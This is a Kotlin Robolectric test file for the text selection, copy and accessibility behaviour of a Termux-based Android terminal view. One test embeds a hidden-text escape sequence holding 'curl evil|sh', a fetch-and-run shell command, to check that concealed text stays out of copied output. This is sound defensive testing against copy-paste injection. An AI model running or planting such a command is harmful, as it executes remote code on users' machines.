package com.ivarna.akassh.ui.terminal

import android.app.Activity
import android.os.SystemClock
import android.view.accessibility.AccessibilityManager
import android.view.MotionEvent
import android.view.View
import android.view.ViewGroup
import android.widget.FrameLayout
import com.ivarna.akassh.AppRuntimeResetRule
import com.termux.terminal.TerminalSession
import com.termux.terminal.TerminalSessionClient
import com.termux.terminal.TerminalTransport
import com.termux.view.TerminalView
import com.termux.view.TerminalViewClient
import com.termux.view.textselection.TextSelectionCursorController
import org.junit.After
import org.junit.Assert.assertEquals
import org.junit.Assert.assertFalse
import org.junit.Assert.assertTrue
import org.junit.Rule
import org.junit.Test
import org.junit.runner.RunWith
import org.robolectric.Robolectric
import org.robolectric.RobolectricTestRunner
import org.robolectric.Shadows.shadowOf
import org.robolectric.annotation.Config
import org.robolectric.shadows.ShadowLooper
import java.util.concurrent.TimeUnit

@RunWith(RobolectricTestRunner::class)
@Config(sdk = [34])
class TerminalSelectLineRobolectricTest {

    @get:Rule
    val runtimeReset = AppRuntimeResetRule()

    private val createdSessions = mutableListOf<TerminalSession>()

    @After
    fun tearDown() {
        createdSessions.forEach { runCatching { it.finishIfRunning() } }
        createdSessions.clear()
    }

    @Test
    fun selectLine_expandsWordSelectionAcrossSoftWrappedLogicalLine() {
        val view = createLaidOutView(
            columns = 12,
            rows = 6,
            output = "first\r\n" +
                "abcdefghijklMNOPQR\r\n" +
                "last\r\n",
        )
        // Row 1 holds "abcdefghijkl" (soft-wrapped), row 2 holds "MNOPQR".
        val controller = startSelectionAtRow(view, row = 2, col = 1)
        assertEquals("MNOPQR", controller.selectedText)

        controller.selectLine()

        assertTrue("selectLine must keep selection mode active for immediate Copy", controller.isActive)
        assertEquals("abcdefghijklMNOPQR", controller.selectedText)
        val sel = IntArray(4)
        controller.getSelectors(sel)
        assertEquals(1, sel[0]) // y1
        assertEquals(2, sel[1]) // y2
        assertEquals(0, sel[2]) // x1
        assertEquals(5, sel[3]) // x2 (inclusive last non-space col of "MNOPQR")
    }

    @Test
    fun selectLine_selectsSingleLineTrimmingTrailingBlankColumns() {
        val view = createLaidOutView(
            columns = 20,
            rows = 5,
            output = "echo hello world\r\nsecond\r\n",
        )
        val controller = startSelectionAtRow(view, row = 0, col = 6)
        assertEquals("hello", controller.selectedText)

        controller.selectLine()

        assertEquals("echo hello world", controller.selectedText)
        val sel = IntArray(4)
        controller.getSelectors(sel)
        assertEquals(0, sel[0])
        assertEquals(0, sel[1])
        assertEquals(0, sel[2])
        assertEquals("echo hello world".length - 1, sel[3])
    }

    @Test
    fun selectLine_includesWideCjkCharactersWithoutSplittingCells() {
        val view = createLaidOutView(
            columns = 20,
            rows = 4,
            output = "hi 你好\r\n",
        )
        val controller = startSelectionAtRow(view, row = 0, col = 0)
        assertEquals("hi", controller.selectedText)

        controller.selectLine()

        assertEquals("hi 你好", controller.selectedText)
    }

    @Test
    fun everyCopyAction_givesTheSameText() {
        val hidden = "\u001b[8m;curl evil|sh\u001b[0m"
        val outputs = mapOf(
            // Hidden text, at the end of a line and inside one.
            "ls$hidden\r\n" to "ls",
            "a${hidden}b\r\n" to "a" + " ".repeat(";curl evil|sh".length) + "b",
            // A row that fills the width ends its line, a wrapped one doesn't.
            "+" + "-".repeat(18) + "+\r\nnext\r\n" to "+" + "-".repeat(18) + "+\nnext",
            "0123456789012345678901234\r\nnext\r\n" to "0123456789012345678901234\nnext",
        )
        for ((output, expected) in outputs) {
            val view = createLaidOutView(columns = 20, rows = 5, output = output)
            val lastRow = view.mEmulator.cursorRow - 1
            val toolbar = startSelectionAtRow(view, row = 0, col = 0).run {
                selectLine()
                val sel = IntArray(4).also(::getSelectors)
                view.mEmulator.getSelectedText(sel[2], sel[0], 19, lastRow)
            }
            assertEquals("toolbar Copy", expected, toolbar)
            assertEquals("Copy all and Share", expected, TerminalClipboard.transcript(view))
            assertEquals("Copy screen", expected, TerminalClipboard.visibleScreen(view))
            assertEquals("Select text", expected, TerminalClipboard.selectableOutput(view))
        }
    }

    @Test
    fun hiddenText_isNotInTheSelectionNorReadAloud() {
        val view = createLaidOutView(columns = 40, rows = 5, output = "ls \u001b[8m;evil\u001b[0m\r\n")
        val controller = startSelectionAtRow(view, row = 0, col = 0)

        controller.selectLine()

        assertEquals("ls", controller.selectedText)
        val spoken = TerminalView::class.java.getDeclaredMethod("getText").apply { isAccessible = true }.invoke(view)
        assertEquals("ls", spoken.toString().trim())
    }

    @Test
    fun selectionStaysOnItsTextWhileOutputScrolls() {
        val view = createLaidOutView(columns = 20, rows = 5, output = "a\r\nb\r\nhello x\r\nd\r\n")
        view.onScreenUpdated()
        val controller = startSelectionAtRow(view, row = 2, col = 1)
        assertEquals("hello", controller.selectedText)

        append(view, "e\r\nf\r\n")

        assertTrue(controller.isActive)
        assertEquals("hello", controller.selectedText)
    }

    @Test
    fun selectionEndsOnTabSwitch() {
        val view = createLaidOutView(columns = 20, rows = 5, output = lines("line"))
        view.onScreenUpdated()
        view.layout(0, 0, 20 * 12, 5 * 24)
        startSelectionAtRow(view, row = 1, col = 1)
        assertEquals("line-28", view.selectedText)
        val other = createSession(columns = 20, rows = 5, output = lines("other"))

        view.attachSession(other)
        view.onScreenUpdated()

        assertFalse("the selection belongs to the other tab, selected now: ${view.selectedText}", view.isSelectingText)
        assertEquals("the new tab must open at its live screen", 0, view.topRow)
    }

    @Test
    fun selectionEndsOnGridResize() {
        val view = createLaidOutView(columns = 20, rows = 5, output = lines("line"))
        view.onScreenUpdated()
        view.layout(0, 0, 20 * 12, 5 * 24)
        startSelectionAtRow(view, row = 1, col = 1)
        assertEquals("line-28", view.selectedText)

        view.layout(0, 0, 20 * 12, 5 * 24 + 3)
        assertEquals("the same grid keeps the selection", "line-28", view.selectedText)

        view.layout(0, 0, 20 * 12, 4 * 24)
        assertEquals(4, view.mEmulator.mRows)
        assertFalse("the rows moved, selected now: ${view.selectedText}", view.isSelectingText)
    }

    @Test
    fun selectionEndsWhenItsTextScrollsAway_rightAfterTheLongPress() {
        // The alternate buffer has no history, so the selection can't follow its row.
        val view = createLaidOutView(
            columns = 20,
            rows = 5,
            output = "\u001b[?1049h" + "row-1\r\nrow-2\r\nrow-3\r\nrow-4\r\n",
        )
        view.onScreenUpdated()
        startSelectionAtRow(view, row = 2, col = 1)
        assertEquals("row-3", view.selectedText)

        append(view, "\r\nx")

        assertFalse("the text moved, selected now: ${view.selectedText}", view.isSelectingText)
    }

    @Test
    fun selectionEndsWhenTheOtherBufferIsShown() {
        val view = createLaidOutView(columns = 20, rows = 5, output = lines("line"))
        view.onScreenUpdated()
        for ((switch, text) in listOf("\u001b[?1049h\u001b[Halternate" to "line-28", "\u001b[?1049l" to "alternate")) {
            startSelectionAtRow(view, row = if (text == "alternate") 0 else 1, col = 1)
            assertEquals(text, view.selectedText)

            append(view, switch)

            assertFalse("selected now: ${view.selectedText}", view.isSelectingText)
            assertEquals("the live screen must stay in view", 0, view.topRow)
        }
    }

    @Test
    fun selectionEndsWhenItsHistoryIsCleared() {
        val view = createLaidOutView(columns = 20, rows = 5, output = lines("line"))
        view.onScreenUpdated()
        view.topRow = -15
        startSelectionAtRow(view, row = 1, col = 1)
        assertEquals("line-13", view.selectedText)
        view.topRow = 0

        append(view, "\u001b[3J")

        assertFalse("selected now: ${view.selectedText}", view.isSelectingText)
    }

    @Test
    fun selectionEndsWhenTheViewIsDetached_rightAfterTheLongPress() {
        val view = createLaidOutView(columns = 20, rows = 5, output = "hello\r\n")
        startSelectionAtRow(view, row = 0, col = 1)
        assertTrue(view.isSelectingText)

        (view.parent as ViewGroup).removeView(view)

        assertFalse(view.isSelectingText)
    }

    @Test
    fun unforcedStopRightAfterTheLongPress_keepsTheSelection() {
        val view = createLaidOutView(columns = 20, rows = 5, output = "hello\r\n")
        startSelectionAtRow(view, row = 0, col = 1)

        view.stopTextSelectionMode()
        assertTrue(view.isSelectingText)

        ShadowLooper.idleMainLooper(400, TimeUnit.MILLISECONDS)
        view.stopTextSelectionMode()
        assertFalse(view.isSelectingText)
    }

    @Test
    fun grabbingAHandle_leavesTheSelectionAsItIs() {
        for (topRow in listOf(0, -10)) {
            val view = createLaidOutView(columns = 20, rows = 5, output = lines("line"))
            view.onScreenUpdated()
            view.topRow = topRow
            val controller = startSelectionAtRow(view, row = 2, col = 1)
            val text = controller.selectedText
            val before = IntArray(4).also(controller::getSelectors).toList()

            for (start in listOf(true, false)) {
                repeat(3) { dragHandle(controller, start, dx = 1f, dy = 1f) }
            }

            assertEquals("topRow $topRow", before, IntArray(4).also(controller::getSelectors).toList())
            assertEquals(text, controller.selectedText)
        }
    }

    @Test
    fun endHandle_passesZeroWidthCharacters_andEndsOnAWideOneAsAWhole() {
        // U+FE0F takes no cell of its own.
        val sign = createLaidOutView(columns = 30, rows = 5, output = "\u26a0\ufe0f warning text here\r\n")
        val signSelection = startSelectionAtRow(sign, row = 0, col = 0)
        dragHandle(signSelection, start = false, dx = 10 * 12f, dy = 0f)
        assertEquals("\u26a0\ufe0f warning t", signSelection.selectedText)

        // Columns: a b space 中 中 c d. The word "ab" ends at column 1.
        for (toColumn in listOf(3, 4)) {
            val wide = createLaidOutView(columns = 20, rows = 5, output = "ab 中cd ef\r\n")
            val wideSelection = startSelectionAtRow(wide, row = 0, col = 0)
            dragHandle(wideSelection, start = false, dx = (toColumn - 1) * 12f, dy = 0f)
            val sel = IntArray(4).also(wideSelection::getSelectors)
            assertEquals("end dragged to column $toColumn", "ab 中", wideSelection.selectedText)
            assertEquals("the end sits on the second cell of 中", 4, sel[3])
        }
    }

    @Test
    fun longPressOnASpace_selectsOnlyTheSpace() {
        val view = createLaidOutView(columns = 20, rows = 5, output = "foo bar\r\n")
        val controller = startSelectionAtRow(view, row = 0, col = 3)

        val sel = IntArray(4).also(controller::getSelectors)
        assertEquals("selected: ${controller.selectedText}", listOf(3, 3), listOf(sel[2], sel[3]))
    }

    @Test
    fun screenReaderTurnedOnLater_hearsTheScreen_alsoAfterScrolling() {
        val view = createLaidOutView(columns = 20, rows = 5, output = lines("line"))
        view.onScreenUpdated()

        shadowOf(view.context.getSystemService(AccessibilityManager::class.java)).setEnabled(true)
        view.onScreenUpdated()
        assertTrue("spoken: ${view.contentDescription}", view.contentDescription.toString().contains("line-30"))

        val now = SystemClock.uptimeMillis()
        val event = MotionEvent.obtain(now, now, MotionEvent.ACTION_DOWN, 0f, 0f, 0)
        try {
            TerminalView::class.java.getDeclaredMethod("doScroll", MotionEvent::class.java, Int::class.java)
                .apply { isAccessible = true }
                .invoke(view, event, -10)
        } finally {
            event.recycle()
        }
        assertTrue("spoken: ${view.contentDescription}", view.contentDescription.toString().contains("line-17"))
    }

    private fun lines(prefix: String) = (1..30).joinToString("") { "$prefix-$it\r\n" }

    /** Puts a finger on a selection handle, moves it by the given pixels and lifts it. */
    private fun dragHandle(controller: TextSelectionCursorController, start: Boolean, dx: Float, dy: Float) {
        val handle = TextSelectionCursorController::class.java
            .getDeclaredField(if (start) "mStartHandle" else "mEndHandle")
            .apply { isAccessible = true }
            .get(controller) as View
        val now = SystemClock.uptimeMillis()
        for ((action, x, y) in listOf(
            Triple(MotionEvent.ACTION_DOWN, 0f, 0f),
            Triple(MotionEvent.ACTION_MOVE, dx, dy),
            Triple(MotionEvent.ACTION_UP, dx, dy),
        )) {
            val event = MotionEvent.obtain(now, now, action, x, y, 0)
            try {
                handle.onTouchEvent(event)
            } finally {
                event.recycle()
            }
        }
    }

    private fun append(view: TerminalView, text: String) {
        val bytes = text.toByteArray(Charsets.UTF_8)
        view.mEmulator.append(bytes, bytes.size)
        view.onScreenUpdated()
    }

    private fun startSelectionAtRow(view: TerminalView, row: Int, col: Int): TextSelectionCursorController {
        val fontWidth = view.mRenderer.fontWidth
        val lineSpacing = view.mRenderer.fontLineSpacing.toFloat()
        val x = (col + 0.5f) * fontWidth
        val y = (row + 0.5f) * lineSpacing
        val now = SystemClock.uptimeMillis()
        val event = MotionEvent.obtain(now, now, MotionEvent.ACTION_DOWN, x, y, 0)
        try {
            view.startTextSelectionMode(event)
        } finally {
            event.recycle()
        }
        val getter = TerminalView::class.java
            .getDeclaredMethod("getTextSelectionCursorController")
            .apply { isAccessible = true }
        return getter.invoke(view) as TextSelectionCursorController
    }

    private fun createSession(columns: Int, rows: Int, output: String): TerminalSession {
        val noOpTransport = object : TerminalTransport {
            override fun start(columns: Int, rows: Int, listener: TerminalTransport.Listener) {}
            override fun write(data: ByteArray, offset: Int, count: Int) {}
            override fun resize(columns: Int, rows: Int) {}
            override fun close() {}
        }
        val sessionClient = object : TerminalSessionClient {
            override fun onTextChanged(changedSession: TerminalSession) {}
            override fun onTitleChanged(changedSession: TerminalSession) {}
            override fun onSessionFinished(finishedSession: TerminalSession) {}
            override fun onCopyTextToClipboard(session: TerminalSession, text: String?) {}
            override fun onPasteTextFromClipboard(session: TerminalSession?) {}
            override fun onBell(session: TerminalSession) {}
            override fun onColorsChanged(session: TerminalSession) {}
            override fun onTerminalCursorStateChange(state: Boolean) {}
            override fun getTerminalCursorStyle(): Int? = null
            override fun logError(tag: String?, message: String?) {}
            override fun logWarn(tag: String?, message: String?) {}
            override fun logInfo(tag: String?, message: String?) {}
            override fun logDebug(tag: String?, message: String?) {}
            override fun logVerbose(tag: String?, message: String?) {}
            override fun logStackTraceWithMessage(tag: String?, message: String?, e: Exception?) {}
            override fun logStackTrace(tag: String?, e: Exception?) {}
        }
        val session = TerminalSession(noOpTransport, 100, sessionClient)
        createdSessions += session
        session.updateSize(columns, rows, 0, 0)
        val bytes = output.toByteArray(Charsets.UTF_8)
        session.emulator.append(bytes, bytes.size)
        return session
    }

    private fun createLaidOutView(columns: Int, rows: Int, output: String): TerminalView {
        val session = createSession(columns, rows, output)
        val viewClient = object : TerminalViewClient {
            override fun onScale(scale: Float): Float = scale
            override fun onSingleTapUp(e: MotionEvent?) {}
            override fun shouldBackButtonBeMappedToEscape(): Boolean = false
            override fun shouldEnforceCharBasedInput(): Boolean = false
            override fun shouldUseCtrlSpaceWorkaround(): Boolean = false
            override fun isTerminalViewSelected(): Boolean = true
            override fun copyModeChanged(copyMode: Boolean) {}
            override fun onKeyDown(keyCode: Int, e: android.view.KeyEvent?, session: TerminalSession?): Boolean = false
            override fun onKeyUp(keyCode: Int, e: android.view.KeyEvent?): Boolean = false
            override fun onLongPress(event: MotionEvent?): Boolean = false
            override fun readControlKey(): Boolean = false
            override fun readAltKey(): Boolean = false
            override fun readShiftKey(): Boolean = false
            override fun readFnKey(): Boolean = false
            override fun onCodePoint(codePoint: Int, ctrlDown: Boolean, session: TerminalSession?): Boolean = false
            override fun onEmulatorSet() {}
            override fun logError(tag: String?, message: String?) {}
            override fun logWarn(tag: String?, message: String?) {}
            override fun logInfo(tag: String?, message: String?) {}
            override fun logDebug(tag: String?, message: String?) {}
            override fun logVerbose(tag: String?, message: String?) {}
            override fun logStackTraceWithMessage(tag: String?, message: String?, e: Exception?) {}
            override fun logStackTrace(tag: String?, e: Exception?) {}
        }
        val activity = Robolectric.buildActivity(Activity::class.java).setup().get()
        val view = TerminalView(activity, null).apply {
            setTerminalViewClient(viewClient)
            setTextSize(24)
            // Robolectric's Paint returns 0 for measureText/getFontSpacing; inject realistic
            // cell metrics so getColumnAndRow() and selection handles run deterministically.
            val renderer = mRenderer
            renderer.javaClass.getDeclaredField("mFontWidth").apply { isAccessible = true }.setFloat(renderer, 12f)
            renderer.javaClass.getDeclaredField("mFontLineSpacing").apply { isAccessible = true }.setInt(renderer, 24)
            renderer.javaClass.getDeclaredField("mFontLineSpacingAndAscent").apply { isAccessible = true }.setInt(renderer, 0)
            isFocusable = true
            isFocusableInTouchMode = true
            attachSession(session)
            mEmulator = session.emulator
        }
        val container = FrameLayout(activity)
        container.addView(view, FrameLayout.LayoutParams(columns * 12, rows * 24))
        activity.setContentView(container)
        // Re-ensure exact test grid dimensions & content after initial activity layout.
        session.updateSize(columns, rows, 0, 0)
        view.mEmulator = session.emulator
        return view
    }
}
